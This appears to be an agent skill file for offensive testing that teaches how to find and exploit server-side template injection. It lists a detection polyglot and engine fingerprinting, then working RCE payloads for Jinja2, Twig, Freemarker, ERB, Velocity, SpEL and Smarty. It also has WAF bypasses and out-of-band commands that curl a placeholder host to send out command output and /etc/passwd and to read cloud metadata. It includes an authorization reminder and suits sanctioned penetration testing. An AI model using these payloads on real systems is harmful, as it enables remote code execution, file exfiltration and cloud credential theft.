---
name: hunt-ssti
description: 'Hunts server-side template injection (SSTI) on web applications and APIs — any
  feature that composes user input into a server-rendered template before output: email
  templates (order confirmations, password resets, welcome mail), PDF/report/invoice
  generators, CMS preview / page-builder / theme editors, error pages that reflect input, and
  profile name/bio fields. Covers the detection polyglot {{7*7}}${7*7}#{7*7}<%=7*7%>*{7*7},
  engine fingerprinting (Jinja2/Flask, Twig/Symfony, Freemarker/Java, Velocity, ERB/Rails,
  Spring SpEL/Thymeleaf, Smarty, Mako, Handlebars, Pug/EJS), error-reveal fingerprinting,
  sandbox escape, blind/out-of-band SSTI in email and PDF pipelines, WAF and filter bypasses,
  and SSTI-to-RCE class-walker / Execute-utility / filter-callback chains. Use when testing a
  field rendered through a template, hunting RCE via template rendering, fingerprinting a
  template engine, or validating a blind SSTI in an email/PDF generator. Activates for
  ?name=/?template=/?content=/?body= parameters, render/preview/email-template endpoints,
  a reflected 49 or 7777777, SpEL/Jinja2 errors, and interactsh/Burp Collaborator callbacks.

  '
domain: cybersecurity
subdomain: web-application-security
tags:
- SSTI
- template-injection
- web-application
- Jinja2
- Twig
- Freemarker
- ERB
- SpEL
- RCE
- out-of-band
- bug-bounty
- ATT&CK-T1190
- ATT&CK-T1059
- OWASP-A03
version: 1.0.0
author: 'uphiago (recon-skills, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1190
- T1059
owasp:
- A03:2021-Injection
related_skills:
- hunt-rce
- hunt-xss
- hunt-ssrf
- hunt-file-upload
---
# Hunt: Server-Side Template Injection (SSTI)

## When to Use

Use this skill when the target renders user-controlled input through a server-side template
engine. SSTI is one of the fastest paths to RCE: detection is a single `{{7*7}}`, and on most
engines escalation needs only one more payload. It is reliable to detect because template
expressions evaluate **before** HTML encoding — `49` appears in the rendered output even when
the surrounding page is otherwise properly escaped.

Every field that ends up inside a server-rendered template is a candidate. Priority targets:

- **Email templates** — order confirmations, password resets, welcome mail that interpolate a
  user-supplied name/field. Usually blind (rendered server-side, mailed to the user) but fully
  exploitable.
- **PDF / report / invoice generators** — name/address fields re-rendered through a template.
- **CMS preview / page-builder / theme editors** — fragments stored then rendered server-side.
- **Error pages** — 404/500 handlers that echo the path or message into a template.
- **Profile name/bio**, inline translation strings (Rails `t()` interpolation), and any
  `render_template_string()` / `Template(...)` / `$twig->render(...)` reachable from input.

**Authorization:** only test targets covered by an explicit, written engagement scope. SSTI
escalates to OS command execution on the rendering host — keep detection probes arithmetic
(`{{7*7}}`), and when proving RCE prefer a benign marker (`id`, a unique OOB callback) over
destructive commands. Confirm the rendering service and any cloud account are in scope.

## Prerequisites

- A proxy (Burp/ZAP) and the ability to submit input into each reflection point, including
  fields that surface only later (email/PDF) — those need an out-of-band confirmation.
- An OOB listener you control: **interactsh-client** or **Burp Collaborator** — mandatory for
  blind SSTI (email templates, PDF generation, sandboxed-output cases).
- Knowledge of the stack (response headers, framework) to bias the fingerprint — Flask/Django →
  Jinja2, Symfony → Twig, Rails → ERB, Tomcat → Freemarker/Velocity/Thymeleaf.

## The Evaluation Gate (read first — non-negotiable)

**A reflected payload is not SSTI. A server-side *evaluated* expression is.** This is the
grounding discipline: distinguish "the engine computed my expression" from "my literal text
came back."

**NOT confirmation:**
- The response contains your literal `{{7*7}}` unchanged — that is reflection (possible XSS,
  not SSTI).
- A different error for `{{` vs normal input — could be a generic input validator.

**IS confirmation:**
- The response contains the **computed result**: `49` for `{{7*7}}`, or `7777777` for
  `{{7*'7'}}` on Jinja2 — proving server-side evaluation.
- For blind sinks (email/PDF), a unique **OOB callback** (DNS/HTTP) fired by an RCE primitive,
  tying the hit to the specific field.

**Severity nuance:** `{{7*7}} → 49` inside a *sandboxed* engine (Jinja2 `SandboxedEnvironment`,
Twig sandbox) with no working escape is **Medium SSTI**, not Critical RCE. Claim RCE only after
a proven `id`/`whoami` output or an OOB callback with a unique marker.

## Workflow

### Phase 1 — Detection & fingerprinting

**Step 1 — Probe every reflection point.** Submit the detection polyglot in each candidate
field (name, bio, search, URL params, email/template inputs):
```
{{7*7}}${7*7}#{7*7}<%= 7*7 %>*{7*7}
```
Look for `49` (or `7777777`) in the response. The polyglot covers double-curly, dollar-curly,
hash-curly, ERB, and star-curly engines in one shot.

**Step 2 — Fingerprint the engine.** Once a `49`/`7777777` confirms SSTI, narrow the engine:
```
{{7*'7'}}     → 7777777 = Jinja2 (Python string repeat) ; 49 = Twig (PHP numeric coercion)
${7*7}        → 49 = Freemarker / Velocity / Mako (Java/Python ${...})
<%= 7*7 %>    → 49 = ERB (Ruby on Rails)
*{7*7}        → 49 = Thymeleaf / Spring SpEL (Java)
${user.name}  → leaks a property = Spring Boot SpEL in header/cookie context
```

**Step 3 — Error-reveal fingerprinting.** Submit a deliberately malformed expression
(`{{badger` with no closing braces). The stack trace often names the engine, framework version,
and file paths:
```
"Template '{{user_input}}' not found"          → Twig (Symfony)
"org.springframework.expression.spel..."       → Spring / Thymeleaf (SpEL)
"Method __construct not found" / "Undefined variable: 7*7" → Smarty
```
Header signals corroborate: `X-Powered-By: Express` → Pug/EJS/Handlebars; `Server: Apache
Tomcat` → Freemarker/Velocity/Thymeleaf; `X-Powered-By: PHP` → Twig/Smarty.

**Step 4 — Classify the context.** HTML vs attribute vs JavaScript vs blind (email/PDF where
only the side effect is observable). This decides whether you read output inline or via OOB.

### Phase 2 — Escalation to RCE

Use the engine-specific primitive. These are the canonical, current payloads:

**Jinja2 (Python / Flask / Django):**
```python
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
{{lipsum.__globals__['os'].popen('id').read()}}                 # works under SandboxedEnvironment
{{cycler.__init__.__globals__.os.popen('id').read()}}
{{get_flashed_messages.__globals__.__builtins__.open('/etc/passwd').read()}}   # file read
{{''.__class__.__mro__[1].__subclasses__()}}                    # class walker (index hunting)
```

**Twig (PHP / Symfony):**
```php
{{['id']|filter('system')}}
{{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('id')}}
```

**Freemarker (Java):**
```java
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
```

**ERB (Ruby on Rails):**
```ruby
<%= system("id") %>
<%= `id` %>
<%= IO.popen("id").read %>
```

**Velocity (Java):**
```java
#set($rt=$class.inspect("java.lang.Runtime").type.getRuntime())
$rt.exec("id")
```

**Spring SpEL / Thymeleaf (Java):**
```java
${T(java.lang.Runtime).getRuntime().exec("id")}
*{T(java.lang.Runtime).getRuntime().exec("id")}
```

**Smarty (PHP):**
```php
{php}echo shell_exec("id");{/php}
{system('id')}
```

### Phase 3 — Blind SSTI (email / PDF / sandboxed output)
When the engine evaluates but the output is never returned to you, exfiltrate out-of-band.
Sub-tag the callback per sink so a hit identifies the field:
```bash
# Jinja2 — DNS exfil of command output
{{lipsum.__globals__.os.popen('nslookup $(whoami).email.YOUR.oast.pro').read()}}

# Twig — HTTP callback
{{_self.env.registerUndefinedFilterCallback('system')}}{{_self.env.getFilter('curl http://YOUR.oast.pro/twig')}}

# Freemarker — HTTP callback
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("curl http://YOUR.oast.pro/fm")}

# ERB — HTTP callback
<%= system("curl http://YOUR.oast.pro/erb") %>
```
Send the payload, wait 30–120s, poll the listener. Claim RCE only on a confirmed callback.

### Phase 4 — Chain
With RCE confirmed, demonstrate concrete impact (each as a single OOB-confirmed step):
```bash
{{lipsum.__globals__.os.popen('curl http://YOUR.oast.pro/$(hostname)').read()}}                 # host identity
{{lipsum.__globals__.os.popen('curl -F "f=@/etc/passwd" http://YOUR.oast.pro/exfil').read()}}   # file exfil
{{lipsum.__globals__.os.popen('curl http://169.254.169.254/latest/meta-data/').read()}}         # cloud metadata → hunt-ssrf
```

## Payload / Bypass Reference

```
# Detection polyglot   {{7*7}}${7*7}#{7*7}<%= 7*7 %>*{7*7}      → 49 / 7777777 = SSTI
# Jinja2 vs Twig       {{7*'7'}}  → 7777777 Jinja2 | 49 Twig
# Jinja2 RCE           {{config.__class__.__init__.__globals__['os'].popen('id').read()}}
# Jinja2 sandbox       {{lipsum.__globals__['os'].popen('id').read()}}
# Twig RCE             {{['id']|filter('system')}}
# Freemarker RCE       <#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
# ERB RCE              <%= `id` %>
# SpEL/Thymeleaf RCE   ${T(java.lang.Runtime).getRuntime().exec("id")}
# Smarty RCE           {php}echo shell_exec("id");{/php}

# --- Filter / WAF bypasses ---
# Blocked {{ }}        Jinja2/Twig statement form: {% print(7*7) %}  /  {%print(...)%}
# Blocked ${ }         Freemarker statement form:  <#assign ...>  ;  ERB <%= %> stays available
# Attr-based Jinja2    {{request|attr('application')|attr('\x5f\x5fglobals\x5f\x5f')|...}}
# Length-limited       prefer the ~50-char lipsum primitive; move long chains into POST bodies
# Output-encoded page  evaluation precedes HTML encoding — 49 still appears; use OOB for blind
```

## Validation Gate (before reporting)

Confirm all three — this is the grounding gate that separates a finding from a guess:

1. **What can the attacker do now?** Show the *evaluated* result (`49`/`7777777`) and, for an
   RCE claim, the command output (`id`/`whoami`) or a unique OOB callback. Reflection of the
   literal payload is not SSTI.
2. **What does the victim lose?** RCE on the rendering host → server/data compromise? Reachable
   cloud credentials? If only a sandboxed `49` with no working escape, it is Medium SSTI, not
   Critical RCE — say so and prove the boundary you could not cross.
3. **Reproducible in 10 minutes from scratch?** Sink still live, payload still evaluates, the
   OOB callback fires reliably (not intermittently), and a second person can follow the steps.

## Key Concepts

| Term | Definition |
|------|-----------|
| **SSTI** | User input parsed as a template expression and evaluated server-side before output encoding |
| **Detection polyglot** | `{{7*7}}${7*7}#{7*7}<%=7*7%>*{7*7}` — one probe covering the major engine syntaxes |
| **Fingerprint** | Narrowing the engine via differential payloads (`{{7*'7'}}`) and error messages |
| **Class walker** | Jinja2 traversal (`__class__.__mro__.__subclasses__`) reaching `os`/`subprocess` for RCE |
| **Sandbox escape** | Bypassing `SandboxedEnvironment`/Twig sandbox via still-reachable globals (`lipsum`, `_self.env`) |
| **Blind SSTI** | Evaluation with no returned output (email/PDF) — confirmed via OOB callbacks |
| **SpEL** | Spring Expression Language; `${T(...)...}` reaches `java.lang.Runtime` for RCE |

## Tools & Systems

- **Burp / ZAP** — deliver payloads to every reflection point and read evaluated output
- **interactsh / Burp Collaborator** — OOB confirmation for blind SSTI (email, PDF, sandbox)
- **curl** — quick manual probing of GET/POST sinks and header/cookie injection
- **tplmap** — semi-automated SSTI detection/exploitation (verify its findings against the Gate)

## Common Pitfalls

- **Calling reflection "SSTI."** If `{{7*7}}` comes back literally, the engine did not evaluate
  it — that is XSS territory, not SSTI (see the Evaluation Gate).
- **Skipping the fingerprint.** Firing a Jinja2 payload at a Twig/Freemarker engine wastes the
  shot and can trip a WAF — confirm the engine with `{{7*'7'}}` and errors first.
- **Overclaiming sandboxed SSTI as RCE.** A `49` inside a sandbox with no escape is Medium, not
  Critical — prove command execution before writing "RCE."
- **Treating email/PDF as dead ends.** Blind sinks are the highest-value SSTI; wire an OOB
  callback instead of expecting reflected output.
- **Forgetting `before-encoding` evaluation.** A properly HTML-escaping page still shows `49` —
  don't dismiss SSTI just because the page escapes XSS.

## Related Skills & Chains

- **hunt-rce** — SSTI is the easiest path to RCE on Python/Ruby/PHP/Java stacks; the template
  language already exposes the runtime. Escalate fingerprint → class-walker → command exec.
- **hunt-xss** — when the engine sandboxes the runtime but reflects rendered HTML, the same
  reflection often yields stored XSS (e.g., a `<script>` in a rendered email template).
- **hunt-ssrf** — template engines frequently expose URL fetchers/filters before the runtime
  (Twig `include('http://169.254.169.254/...')`), giving SSRF → cloud creds before RCE.
- **hunt-file-upload** — uploaded DOCX/SVG/email templates are re-rendered server-side; a
  Velocity/Freemarker mail-merge over an uploaded doc is an SSTI sink.
- Pairs with Hannibal's recon dorks that surface `?template=`/`?name=`/preview endpoints; this
  skill confirms evaluation and escalates to RCE.

---
*Adapted under MIT from the `recon-skills` project (github.com/uphiago/recon-skills),
re-authored into Hannibal's skill format. Methodology synthesized from public bug-bounty
disclosures; see the source repo for the full report citations.*
